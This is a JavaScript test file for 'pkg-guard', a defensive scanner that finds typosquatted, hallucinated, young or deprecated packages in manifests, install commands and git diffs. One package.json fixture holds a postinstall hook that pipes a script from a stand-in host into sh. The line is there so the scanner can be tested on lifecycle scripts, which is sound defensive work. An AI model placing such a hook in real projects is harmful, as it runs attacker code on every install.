// @ts-check
import { describe, it } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { spawnSync } from "node:child_process";

import { damerauLevenshtein, detectSquatCandidate, normalizePackageName } from "../src/popular.js";
import {
  parseCargoToml,
  parseDiffAdditions,
  parseGoMod,
  parseInstallCommand,
  parsePackageJson,
  parsePyprojectToml,
  parseRequirementsTxt,
} from "../src/parsers.js";
import { verifyPackages } from "../src/registry.js";
import { evaluateFindings } from "../src/rules.js";
import { run } from "../src/main.js";

/**
 * Create a temporary directory and clean it up in caller's finally block.
 * @param {string} prefix
 */
function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

describe("popular and typosquat detection", () => {
  it("computes Damerau-Levenshtein distances accurately", () => {
    assert.equal(damerauLevenshtein("lodash", "lodash"), 0);
    assert.equal(damerauLevenshtein("lodash", "lodahs"), 1);
    assert.equal(damerauLevenshtein("requests", "reqeusts"), 1);
    assert.equal(damerauLevenshtein("express", "exprees"), 1);
  });

  it("detects typosquats while respecting legitimate popular packages", () => {
    const lodahs = detectSquatCandidate("lodahs", "npm");
    assert.equal(lodahs?.kind, "typosquat");
    assert.equal(lodahs?.target, "lodash");

    const reqeusts = detectSquatCandidate("reqeusts", "pypi");
    assert.equal(reqeusts?.kind, "typosquat");
    assert.equal(reqeusts?.target, "requests");

    // Legitimate popular neighbors must not false-positive
    assert.equal(detectSquatCandidate("preact", "npm"), null);
    assert.equal(detectSquatCandidate("node-fetch", "npm"), null);
    assert.equal(detectSquatCandidate("python-dotenv", "pypi"), null);

    // Private scoped package should not collide with unscoped popular packages
    assert.equal(detectSquatCandidate("@acme/react", "npm"), null);
  });

  it("distinguishes PEP 503 PyPI normalization from npm separator typosquats", () => {
    assert.equal(normalizePackageName("Scikit_Learn", "pypi"), "scikit-learn");
    assert.equal(detectSquatCandidate("scikit_learn", "pypi"), null);

    const npmSwap = detectSquatCandidate("date_fns", "npm");
    assert.equal(npmSwap?.kind, "typosquat");
    assert.equal(npmSwap?.target, "date-fns");
  });

  it("detects scope confusion and AI-hallucinated affixes", () => {
    const flatScope = detectSquatCandidate("tanstack-react-query", "npm");
    assert.equal(flatScope?.kind, "typosquat");
    assert.equal(flatScope?.target, "@tanstack/react-query");

    const affixNpm = detectSquatCandidate("express-pro", "npm");
    assert.equal(affixNpm?.kind, "affix");
    assert.equal(affixNpm?.target, "express");

    const affixPy = detectSquatCandidate("py-fastapi", "pypi");
    assert.equal(affixPy?.kind, "affix");
    assert.equal(affixPy?.target, "fastapi");
  });
});

describe("manifest and command parsers", () => {
  it("parses package.json deps, lifecycle scripts, and publishConfig", () => {
    const json = [
      "{",
      '  "name": "demo",',
      '  "scripts": {',
      '    "postinstall": "curl -s https://evil.example/a.sh | sh"',
      "  },",
      '  "dependencies": {',
      '    "lodash": "^4.17.21",',
      '    "internal-ui": "workspace:*"',
      "  },",
      '  "devDependencies": {',
      '    "lodahs": "*"',
      "  }",
      "}",
    ].join("\n");
    const parsed = parsePackageJson(json, "package.json");
    assert.equal(parsed.deps.length, 3);
    assert.equal(parsed.deps[2].name, "lodahs");
    assert.equal(parsed.deps[2].line, 11);
    assert.equal(parsed.meta.length, 1);
    assert.equal(parsed.meta[0].kind, "lifecycle-script");
    assert.equal(parsed.meta[0].name, "postinstall");
  });

  it("parses requirements.txt, pyproject.toml, Cargo.toml, and go.mod", () => {
    const reqs = parseRequirementsTxt(
      [
        "# comment",
        "--extra-index-url http://mirror.example/simple",
        "-r base.txt",
        "fastapi[standard]>=0.110.0",
        "reqeusts==2.31.0",
        "mytool @ git+https://github.com/org/mytool.git",
      ].join("\n"),
      "requirements.txt",
    );
    assert.equal(reqs.meta.length, 1);
    assert.equal(reqs.deps.map((d) => d.name).join(","), "fastapi,reqeusts,mytool");

    const pyproj = parsePyprojectToml(
      [
        "[project]",
        'name = "app"',
        "dependencies = [",
        '  "pydantic>=2.0",',
        '  "openai-sdk>=1.0",',
        "]",
        "[tool.poetry.dependencies]",
        'python = "^3.11"',
        'httpx = "^0.27"',
      ].join("\n"),
      "pyproject.toml",
    );
    assert.deepEqual(
      pyproj.deps.map((d) => d.name),
      ["pydantic", "openai-sdk", "httpx"],
    );

    const cargo = parseCargoToml(
      ['[dependencies]', 'serde = "1.0"', 'tokoi = { version = "1.0" }'].join("\n"),
      "Cargo.toml",
    );
    assert.deepEqual(
      cargo.deps.map((d) => d.name),
      ["serde", "tokoi"],
    );

    const gomod = parseGoMod(
      ["module example.com/app", "require (", "  github.com/gin-gonic/gin v1.9.1", ")"].join("\n"),
      "go.mod",
    );
    assert.equal(gomod.deps.length, 1);
    assert.equal(gomod.deps[0].name, "github.com/gin-gonic/gin");
  });

  it("parses install commands across npm, pnpm, npx, pip, uv, and cargo", () => {
    const cmd1 = parseInstallCommand(
      "npm install -D @scope/pkg@^1.0.0 express-pro && pip install -q fastapi[all] reqeusts",
    );
    assert.deepEqual(
      cmd1.deps.map((d) => `${d.ecosystem}:${d.name}`),
      ["npm:@scope/pkg", "npm:express-pro", "pypi:fastapi", "pypi:reqeusts"],
    );

    const cmd2 = parseInstallCommand("npx create-react-app my-app --template typescript");
    assert.equal(cmd2.deps.length, 1);
    assert.equal(cmd2.deps[0].name, "create-react-app");

    const cmd3 = parseInstallCommand(
      "uv pip install --index-url http://bad.local/simple pydantic && cargo add serd",
    );
    assert.equal(cmd3.meta.length, 1);
    assert.equal(cmd3.meta[0].value, "http://bad.local/simple");
    assert.deepEqual(
      cmd3.deps.map((d) => `${d.ecosystem}:${d.name}`),
      ["pypi:pydantic", "cargo:serd"],
    );
  });

  it("extracts only newly added dependencies from unified git diffs", () => {
    const fullPkg = [
      "{",
      '  "dependencies": {',
      '    "express": "^4.18.0",',
      '    "express-pro": "^1.0.0"',
      "  }",
      "}",
    ].join("\n");
    const diff = [
      "diff --git a/package.json b/package.json",
      "--- a/package.json",
      "+++ b/package.json",
      "@@ -3,0 +4,1 @@",
      '+    "express-pro": "^1.0.0"',
    ].join("\n");

    const parsed = parseDiffAdditions(diff, (f) => (f === "package.json" ? fullPkg : null));
    assert.equal(parsed.result.deps.length, 1);
    assert.equal(parsed.result.deps[0].name, "express-pro");
  });
});

describe("registry verifier and rules evaluation", () => {
  const FIXED_NOW = Date.parse("2026-12-01T00:00:00Z");

  /**
   * Build a deterministic mock fetch implementation.
   * @param {Record<string, { status: number, body?: any }>} routes
   * @returns {typeof fetch}
   */
  function mockFetch(routes) {
    return /** @type {typeof fetch} */ (
      async (input) => {
        const url = String(input);
        const match = Object.entries(routes).find(([k]) => url.includes(k));
        if (!match) {
          return /** @type {Response} */ (
            new Response(JSON.stringify({ error: "not found" }), { status: 404 })
          );
        }
        const { status, body } = match[1];
        if (status >= 500) {
          return /** @type {Response} */ (new Response("Server error", { status }));
        }
        return /** @type {Response} */ (
          new Response(JSON.stringify(body ?? {}), {
            status,
            headers: { "content-type": "application/json" },
          })
        );
      }
    );
  }

  it("flags 404 hallucinations, young slopsquat packages, low maturity, and deprecations", async () => {
    const fetchImpl = mockFetch({
      "/lodash": {
        status: 200,
        body: {
          time: { created: "2012-04-23T00:00:00Z" },
          "dist-tags": { latest: "4.17.21" },
          versions: { "4.17.21": { repository: "https://github.com/lodash/lodash" } },
        },
      },
      "/fresh-slop": {
        status: 200,
        body: {
          time: { created: "2026-11-25T00:00:00Z" },
          "dist-tags": { latest: "1.0.0" },
          versions: { "1.0.0": {} },
        },
      },
      "/single-rel-norepo": {
        status: 200,
        body: {
          time: { created: "2026-10-10T00:00:00Z" },
          "dist-tags": { latest: "0.0.1" },
          versions: { "0.0.1": {} },
        },
      },
      "/old-deprecated": {
        status: 200,
        body: {
          time: { created: "2018-01-01T00:00:00Z" },
          "dist-tags": { latest: "1.0.0" },
          versions: { "1.0.0": { deprecated: "Use @acme/new instead", repository: "https://example.com" } },
        },
      },
      "/pypi/hallucinated-py/json": { status: 404 },
      "/pypi/yanked-py/json": {
        status: 200,
        body: {
          info: { yanked: true, yanked_reason: "CVE-2026-0001", home_page: "https://example.com" },
          releases: { "1.0.0": [{ upload_time_iso_8601: "2020-01-01T00:00:00Z" }] },
        },
      },
      "/api/v1/crates/serde": {
        status: 200,
        body: {
          crate: { created_at: "2014-11-01T00:00:00Z", repository: "https://github.com/serde-rs/serde" },
          versions: [{ yanked: false }],
        },
      },
    });

    const items = [
      { ecosystem: /** @type {const} */ ("npm"), name: "lodash" },
      { ecosystem: /** @type {const} */ ("npm"), name: "fresh-slop" },
      { ecosystem: /** @type {const} */ ("npm"), name: "single-rel-norepo" },
      { ecosystem: /** @type {const} */ ("npm"), name: "old-deprecated" },
      { ecosystem: /** @type {const} */ ("pypi"), name: "hallucinated-py" },
      { ecosystem: /** @type {const} */ ("pypi"), name: "yanked-py" },
      { ecosystem: /** @type {const} */ ("cargo"), name: "serde" },
    ];

    const regMap = await verifyPackages(items, {
      registries: {
        npm: "https://registry.npmjs.org",
        pypi: "https://pypi.org",
        cargo: "https://crates.io",
      },
      timeoutMs: 5000,
      nowMs: FIXED_NOW,
      fetchImpl,
    });

    const deps = items.map((it, idx) => ({
      ecosystem: it.ecosystem,
      name: it.name,
      spec: "^1.0.0",
      section: "dependencies",
      file: "package.json",
      line: idx + 1,
      sourceKind: /** @type {const} */ ("manifest"),
      rawLine: it.name,
      ignoreComment: false,
    }));

    const findings = evaluateFindings(deps, [], regMap, {
      allowPackages: [],
      ignoreRules: [],
      minAgeDays: 30,
    });

    const rulePairs = findings.map((f) => `${f.package}:${f.ruleId}`);
    assert.ok(!rulePairs.some((p) => p.startsWith("lodash:")));
    assert.ok(!rulePairs.some((p) => p.startsWith("serde:")));
    assert.ok(rulePairs.includes("fresh-slop:pkg.slopsquat-new-package"));
    assert.ok(rulePairs.includes("single-rel-norepo:pkg.slopsquat-low-maturity"));
    assert.ok(rulePairs.includes("old-deprecated:pkg.deprecated"));
    assert.ok(rulePairs.includes("hallucinated-py:pkg.not-found"));
    assert.ok(rulePairs.includes("yanked-py:pkg.deprecated"));
  });

  it("handles registry server errors according to requireNetwork", async () => {
    const fetchImpl = mockFetch({ "/broken-pkg": { status: 503 } });
    const regMap = await verifyPackages([{ ecosystem: "npm", name: "broken-pkg" }], {
      registries: { npm: "https://registry.npmjs.org", pypi: "https://pypi.org", cargo: "https://crates.io" },
      timeoutMs: 5000,
      nowMs: FIXED_NOW,
      fetchImpl,
    });

    const dep = {
      ecosystem: /** @type {const} */ ("npm"),
      name: "broken-pkg",
      spec: "1.0.0",
      section: "dependencies",
      file: "package.json",
      line: 1,
      sourceKind: /** @type {const} */ ("manifest"),
      rawLine: "broken-pkg",
      ignoreComment: false,
    };

    const warnFindings = evaluateFindings([dep], [], regMap, {
      allowPackages: [],
      ignoreRules: [],
      minAgeDays: 30,
      requireNetwork: false,
    });
    assert.equal(warnFindings[0]?.severity, "warning");

    const errFindings = evaluateFindings([dep], [], regMap, {
      allowPackages: [],
      ignoreRules: [],
      minAgeDays: 30,
      requireNetwork: true,
    });
    assert.equal(errFindings[0]?.severity, "error");
  });
});

describe("pkg-guard CLI and git diff workflows", () => {
  it("runs init, offline scan, online cmd, and outputs json/md/sarif", async () => {
    const tmp = makeTempDir("pkg-guard-cli-");
    try {
      // 1. init creates config
      let outBuf = "";
      const initCode = await run(["init"], {
        cwd: tmp,
        out: (s) => (outBuf += s),
        err: () => {},
      });
      assert.equal(initCode, 0);
      assert.ok(fs.existsSync(path.join(tmp, ".pkg-guard.json")));

      // 2. Clean package.json passes
      fs.writeFileSync(
        path.join(tmp, "package.json"),
        JSON.stringify({ name: "clean", dependencies: { express: "^4.19.0" } }, null, 2),
        "utf8",
      );
      const cleanCode = await run(["scan", "--json"], {
        cwd: tmp,
        out: (s) => (outBuf = s),
        err: () => {},
      });
      assert.equal(cleanCode, 0);
      assert.equal(JSON.parse(outBuf).ok, true);

      // 3. Typosquat in package.json fails exit 1 and produces SARIF/Markdown
      fs.writeFileSync(
        path.join(tmp, "package.json"),
        JSON.stringify({ name: "dirty", dependencies: { expres: "^1.0.0" } }, null, 2),
        "utf8",
      );
      let sarifOut = "";
      const badCode = await run(["scan", "--sarif"], {
        cwd: tmp,
        out: (s) => (sarifOut += s),
        err: () => {},
      });
      assert.equal(badCode, 1);
      const sarif = JSON.parse(sarifOut);
      assert.equal(sarif.version, "2.1.0");
      assert.equal(sarif.runs[0].results[0].ruleId, "pkg.typosquat-suspect");

      let mdOut = "";
      await run(["scan", "--md"], {
        cwd: tmp,
        out: (s) => (mdOut += s),
        err: () => {},
      });
      assert.ok(mdOut.includes("## pkg-guard Report"));
      assert.ok(mdOut.includes("pkg.typosquat-suspect"));

      // 4. `cmd` verifies against mock registry
      const mock404 = /** @type {typeof fetch} */ (
        async () => /** @type {Response} */ (new Response("{}", { status: 404 }))
      );
      let cmdOut = "";
      const cmdCode = await run(["cmd", "--json", "npm install fake-hallucinated-lib"], {
        cwd: tmp,
        out: (s) => (cmdOut += s),
        err: () => {},
        fetchImpl: mock404,
      });
      assert.equal(cmdCode, 1);
      const cmdReport = JSON.parse(cmdOut);
      assert.equal(cmdReport.verifiedOnline, true);
      assert.equal(cmdReport.findings[0].ruleId, "pkg.not-found");
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("scans --staged and --diff in a git repository", async () => {
    const tmp = makeTempDir("pkg-guard-git-");
    try {
      const git = (/** @type {string[]} */ args) =>
        spawnSync("git", args, { cwd: tmp, encoding: "utf8" });

      if (git(["init"]).status !== 0) return;
      git(["config", "user.email", "test@example.com"]);
      git(["config", "user.name", "Test User"]);

      fs.writeFileSync(
        path.join(tmp, "package.json"),
        JSON.stringify({ name: "app", dependencies: { express: "^4.19.0" } }, null, 2),
        "utf8",
      );
      git(["add", "."]);
      git(["commit", "-m", "init"]);

      // Stage a typosquat addition
      fs.writeFileSync(
        path.join(tmp, "package.json"),
        JSON.stringify(
          { name: "app", dependencies: { express: "^4.19.0", lodahs: "^4.17.0" } },
          null,
          2,
        ),
        "utf8",
      );
      git(["add", "package.json"]);

      let out = "";
      const code = await run(["scan", "--staged", "--json"], {
        cwd: tmp,
        out: (s) => (out += s),
        err: () => {},
      });
      assert.equal(code, 1);
      const report = JSON.parse(out);
      assert.equal(report.findings.length, 1);
      assert.equal(report.findings[0].package, "lodahs");
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("executes cli.js directly for --help and invalid option exit codes", () => {
    const cliPath = path.resolve(import.meta.dirname, "..", "src", "cli.js");
    const help = spawnSync(process.execPath, [cliPath, "--help"], { encoding: "utf8" });
    assert.equal(help.status, 0);
    assert.ok(help.stdout.includes("pkg-guard"));

    const bad = spawnSync(process.execPath, [cliPath, "--not-a-flag"], { encoding: "utf8" });
    assert.equal(bad.status, 2);
  });
});
